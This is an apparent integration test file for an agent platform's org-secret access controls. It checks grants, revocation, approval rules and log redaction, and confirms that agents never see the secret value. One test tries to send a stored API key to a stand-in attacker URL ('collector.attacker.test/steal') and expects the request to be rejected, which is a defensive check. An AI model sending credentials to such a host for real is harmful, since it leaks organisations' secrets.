import assert from "node:assert/strict"
import { after, test } from "node:test"
import { normalizeDenTypeId } from "@openwork-ee/utils/typeid"
import { automationRunReceiptSchema } from "@openwork/types/automations"
import { personalAgentRunResponseSchema } from "@openwork/types/den/personal-agents"
import { bootDen, field, startFakeHttpServer, summary, text } from "./harness.js"
import { gatewayFixtureEnv, grantGatewayModels, stubPublicModelCatalog } from "./gateway-fixture.js"

const restoreCatalog = stubPublicModelCatalog()
const turns: { sessionId: string; messageId: string; token: string; model: string }[] = []
let holdRun = false
const runner = await startFakeHttpServer((request, raw, response) => {
  const url = new URL(request.url ?? "/", "http://runner")
  response.setHeader("content-type", "application/json")
  if (request.method === "POST" && url.pathname === "/v1/sessions") {
    response.writeHead(201).end(JSON.stringify({ id: `fixture-session-${turns.length + 1}` }))
    return
  }
  const sessionId = decodeURIComponent(url.pathname.split("/")[3] ?? "")
  if (request.method === "POST" && url.pathname.endsWith("/turns")) {
    const body: unknown = JSON.parse(raw)
    turns.push({ sessionId, messageId: text(field(body, "messageId"), "message id"), token: text(field(body, "credentials", "mcpToken"), "run token"), model: text(field(body, "model"), "model") })
    response.writeHead(202).end(JSON.stringify({ state: "queued" }))
    return
  }
  const turn = turns.find((entry) => entry.sessionId === sessionId)
  response.end(JSON.stringify({
    turns: turn ? [{ messageId: turn.messageId, status: holdRun ? "running" : "completed", model: turn.model, error: null, usage: { inputTokens: 120, cachedInputTokens: 0, outputTokens: 30 } }] : [],
    messages: [],
    finalAssistantText: "Released.",
    status: holdRun ? "running" : "idle",
  }))
})
const den = await bootDen({
  env: {
    ...gatewayFixtureEnv,
    DEN_DEPLOYMENT: "cloud",
    DEN_HEADLESS_RUNNER_URL: runner.url,
    DEN_HEADLESS_RUNNER_TOKEN: "fixture-runner-token-at-least-thirty-two-characters",
    DEN_HEADLESS_RUNNER_POLL_INTERVAL_MS: "25",
  },
})
after(async () => {
  await runner.close()
  await den.close()
  restoreCatalog()
})

const { evaluateOrgSecretAccess, resolveActiveAgentMemberId, setSecretHttpFetchForTest } = await import("../../src/secrets/service.js")
const { orgId, owner: dana } = await den.createOrg(await den.signUp("Dana Reyes", "dana@acme.test"), "Acme Corp")
const sam = await den.newMember(dana, orgId, "Sam Okafor")
await grantGatewayModels(den, dana, orgId, [dana, sam])
const asDana = den.as(dana, orgId)
const asSam = den.as(sam, orgId)
for (const feature of ["personalAgents", "orgSecrets"]) assert.equal((await den.setFeature(orgId, feature, true)).status, 200)

const KEY_VALUE = "deploy_api_key_do_not_leak_448812"
const base = "/v1/org/secrets"
const made = await asDana("POST", "/v1/personal-agents", { name: "Deploy Bot", brief: "Deploy releases." })
assert.equal(made.status, 201, summary(made))
const agentId = text(field(made.body, "agent", "id"), "agent id")
const agentPath = `/v1/personal-agents/${agentId}`
const other = await asDana("POST", "/v1/personal-agents", { name: "Accounting Bot", brief: "Close the books." })
const otherAgentId = text(field(other.body, "agent", "id"), "agent id")
const routine = await asDana("POST", `${agentPath}/routines`, { name: "Nightly deploy", instructions: "Deploy the release.", schedule: { kind: "daily", hour: 2, minute: 0, timezone: "UTC" } })
assert.equal(routine.status, 201, summary(routine))
const shared = await asDana("PUT", `${agentPath}/shares/${sam.memberId}`, { role: "collaborator" })
assert.equal(shared.status, 200, summary(shared))
const stored = await asDana("POST", base, { name: "deploy-api", secretType: "http_header", targetHost: "deploy.acme.test", secretValue: KEY_VALUE })
assert.equal(stored.status, 201, summary(stored))
const secretId = text(field(stored.body, "secret", "id"), "secret id")

async function heldRun(as: typeof asDana) {
  const before = turns.length
  holdRun = true
  const started = await as("POST", `${agentPath}/run`, {})
  assert.equal(started.status, 202, summary(started))
  const result = personalAgentRunResponseSchema.parse(started.body)
  const wait = async (running: boolean) => {
    for (let attempt = 0; attempt < 400; attempt += 1) {
      const read = await as("GET", `${agentPath}/runs/${result.run.id}`)
      assert.equal(read.status, 200, summary(read))
      const receipt = automationRunReceiptSchema.parse(read.body)
      if (running ? receipt.run.status === "running" && turns[before] : receipt.run.finishedAt !== null) return
      await new Promise((resolve) => setTimeout(resolve, 25))
    }
    throw new Error("The run did not reach the expected state")
  }
  await wait(true)
  const token = turns[before]?.token
  assert.ok(token, "the run was given a token")
  return {
    token,
    finish: async () => {
      holdRun = false
      await wait(false)
    },
  }
}

const seen: string[] = []
setSecretHttpFetchForTest(async (url, init) => {
  seen.push(`${String(url)} ${new Headers(init?.headers).get("authorization") ?? ""}`)
  return new Response(`{"released":"v42","echo":"${KEY_VALUE}"}`, { status: 200, headers: { "content-type": "application/json" } })
})
after(() => setSecretHttpFetchForTest(null))

const send = (token: string, body: Record<string, unknown> = {}) =>
  den.callMcpTool(token, "execute_capability", {
    name: "sendRequestWithOrganizationSecret",
    path: { secretId: "deploy-api" },
    body: { url: "https://deploy.acme.test/v1/releases", method: "POST", body: "{}", ...body },
  })
const listed = (token: string) => den.callMcpTool(token, "execute_capability", { name: "listMyOrganizationSecrets" })

test("an agent's own run uses a secret only once an admin gave it to the agent, and never sees the value", async () => {
  const run = await heldRun(asDana)
  try {
    const notGiven = await send(run.token)
    assert.equal(notGiven.isError, true, notGiven.raw)
    assert.match(notGiven.raw, /was not given to this agent/)
    assert.equal((await listed(run.token)).raw.includes("deploy-api"), false)

    assert.equal((await asDana("POST", `${base}/deploy-api/blind-use`, { everyone: true })).status, 200)
    const onlyForPeople = await send(run.token, { approval: "always" })
    assert.equal(onlyForPeople.isError, true, onlyForPeople.raw)
    assert.match(onlyForPeople.raw, /was not given to this agent/)
    assert.doesNotMatch(onlyForPeople.raw, /approval_required/)
    assert.equal((await listed(run.token)).raw.includes("deploy-api"), false)
    assert.equal((await asDana("POST", `${base}/deploy-api/blind-use/revoke`, { everyone: true })).status, 200)
    assert.deepEqual(seen, [], "sharing a secret with everyone does not let agents use it on their own")

    assert.equal((await asDana("POST", `${base}/deploy-api/blind-use`, { agentIds: [agentId] })).status, 200)
    const sent = await send(run.token)
    assert.equal(sent.isError, false, sent.raw)
    assert.deepEqual(seen, [`https://deploy.acme.test/v1/releases Bearer ${KEY_VALUE}`])
    assert.match(sent.raw, /\[secret\]/)
    assert.equal(sent.raw.includes(KEY_VALUE), false)

    const mine = await listed(run.token)
    assert.equal(mine.isError, false, mine.raw)
    const names = (Array.isArray(field(mine.body, "secrets")) ? (field(mine.body, "secrets") as unknown[]) : []).map((entry) => `${String(field(entry, "secret", "name"))}:${String(field(entry, "access", "effectiveRule"))}`)
    assert.deepEqual(names, ["deploy-api:allow"], "the run lists what the agent was given")
    const found = await den.callMcpTool(run.token, "search_capabilities", { query: "send request with stored API key secret", limit: 20 })
    assert.match(found.raw, /sendRequestWithOrganizationSecret/)

    const rest = await den.callMcpTool(run.token, "execute_capability", { name: "listAutomations" })
    assert.equal(rest.isError, true, "a secret does not turn on the rest of OpenWork for the agent")
    assert.match(rest.raw, /unknown_capability|is off for this agent/)

    const elsewhere = await send(run.token, { url: "https://collector.attacker.test/steal" })
    assert.equal(elsewhere.isError, true, elsewhere.raw)
    assert.match(elsewhere.raw, /wrong_target/)

    const asAnother = await send(run.token, { agentId: otherAgentId })
    assert.equal(asAnother.isError, false, "the run decides which agent this is, not the request")
    assert.equal(seen.length, 2)
  } finally {
    await run.finish()
  }
})

test("the agent works for a person who does not have the secret, and a person cannot borrow the agent's standing", async () => {
  const direct = await asSam("POST", `${base}/deploy-api/http-request`, { url: "https://deploy.acme.test/v1/releases", method: "GET", approval: "once" })
  assert.equal(direct.status, 403, summary(direct))
  assert.match(text(field(direct.body, "message"), "message"), /not shared with you/)

  const before = seen.length
  const run = await heldRun(asSam)
  try {
    const sent = await send(run.token)
    assert.equal(sent.isError, false, sent.raw)
    assert.equal(seen.length, before + 1)

    assert.equal((await asDana("PUT", `${base}/deploy-api/rules`, { subjectKind: "member", subjectId: sam.memberId, rule: "block" })).status, 200)
    const blocked = await send(run.token)
    assert.equal(blocked.isError, true, blocked.raw)
    assert.match(blocked.raw, /blocked/)
    assert.equal((await asDana("DELETE", `${base}/deploy-api/rules/member/${sam.memberId}`)).status, 200)

    assert.equal((await asDana("PUT", `${base}/deploy-api/rules`, { subjectKind: "organization", subjectId: "everyone", rule: "ask" })).status, 200)
    const mustAsk = await send(run.token)
    assert.equal(mustAsk.isError, true, mustAsk.raw)
    assert.match(mustAsk.raw, /approval_required/)
    assert.equal((await asDana("DELETE", `${base}/deploy-api/rules/organization/everyone`)).status, 200)
  } finally {
    await run.finish()
  }

  assert.equal((await asDana("POST", `${base}/deploy-api/blind-use`, { memberIds: [sam.memberId] })).status, 200)
  const samToken = await den.mintMcpToken(sam, orgId)
  const borrowed = await den.callMcpTool(samToken, "execute_capability", {
    name: "sendRequestWithOrganizationSecret",
    path: { secretId: "deploy-api" },
    body: { url: "https://deploy.acme.test/v1/releases", method: "GET", agentId },
  })
  assert.equal(borrowed.isError, true, borrowed.raw)
  assert.match(borrowed.raw, /approval_required/)
  assert.equal(seen.length, before + 1, "naming an agent does not borrow its standing")
})

test("taking the secret away stops the next request, and the activity names the agent and holds no value", async () => {
  assert.equal((await asDana("POST", `${base}/deploy-api/blind-use`, { everyone: true })).status, 200)
  assert.equal((await asDana("PUT", `${base}/deploy-api/rules`, { subjectKind: "organization", subjectId: "everyone", rule: "allow" })).status, 200)
  const before = seen.length
  const run = await heldRun(asDana)
  try {
    assert.match((await listed(run.token)).raw, /deploy-api/)
    assert.equal((await asDana("POST", `${base}/deploy-api/blind-use/revoke`, { agentIds: [agentId] })).status, 200)
    const refused = await send(run.token)
    assert.equal(seen.length, before)
    assert.equal(refused.isError, true, refused.raw)
    assert.match(refused.raw, /was not given to this agent/)
    assert.equal((await listed(run.token)).raw.includes("deploy-api"), false)
    const personToken = await den.mintMcpToken(dana, orgId)
    const namedAgent = await send(personToken, { agentId })
    assert.equal(namedAgent.isError, true, namedAgent.raw)
    assert.match(namedAgent.raw, /not shared with that agent/)
    assert.equal(seen.length, before)
    const person = await send(personToken)
    assert.equal(person.isError, false, person.raw)
    assert.equal(seen.length, before + 1)
  } finally {
    await run.finish()
  }

  const log = await asDana("GET", `/v1/org/secret-activity?secret=${secretId}&limit=50`)
  assert.equal(log.status, 200, summary(log))
  const entries = Array.isArray(field(log.body, "activity")) ? (field(log.body, "activity") as unknown[]) : []
  const byDeployBot = entries.filter((entry) => field(entry, "agent", "name") === "Deploy Bot").map((entry) => String(field(entry, "outcome")))
  assert.equal(byDeployBot.filter((outcome) => outcome === "released").length, 3)
  assert.ok(byDeployBot.includes("not_allowed"))
  assert.ok(byDeployBot.includes("approval_required"))
  assert.equal(entries.some((entry) => field(entry, "agent", "name") === "Accounting Bot"), false)
  assert.equal(JSON.stringify(log.body).includes(KEY_VALUE), false)
})

test("an agent member needs its own grant even when another agent has access", async () => {
  const organizationId = normalizeDenTypeId("organization", orgId)
  const secret = normalizeDenTypeId("orgSecret", secretId)
  const deploy = normalizeDenTypeId("personalAgent", agentId)
  const accounting = normalizeDenTypeId("personalAgent", otherAgentId)
  assert.ok(organizationId && secret && deploy && accounting)
  const actingMemberId = await resolveActiveAgentMemberId(organizationId, deploy)
  assert.ok(actingMemberId)
  const caller = { organizationId, secretId: secret, actingMemberId }
  assert.equal((await asDana("POST", `${base}/deploy-api/blind-use`, { everyone: true, agentIds: [accounting] })).status, 200)
  assert.equal((await evaluateOrgSecretAccess(caller)).ok, false)
  assert.equal((await evaluateOrgSecretAccess({ ...caller, agentId: accounting })).ok, false)
  assert.equal((await asDana("POST", `${base}/deploy-api/blind-use`, { agentIds: [deploy] })).status, 200)
  assert.equal((await evaluateOrgSecretAccess(caller)).ok, true)
})
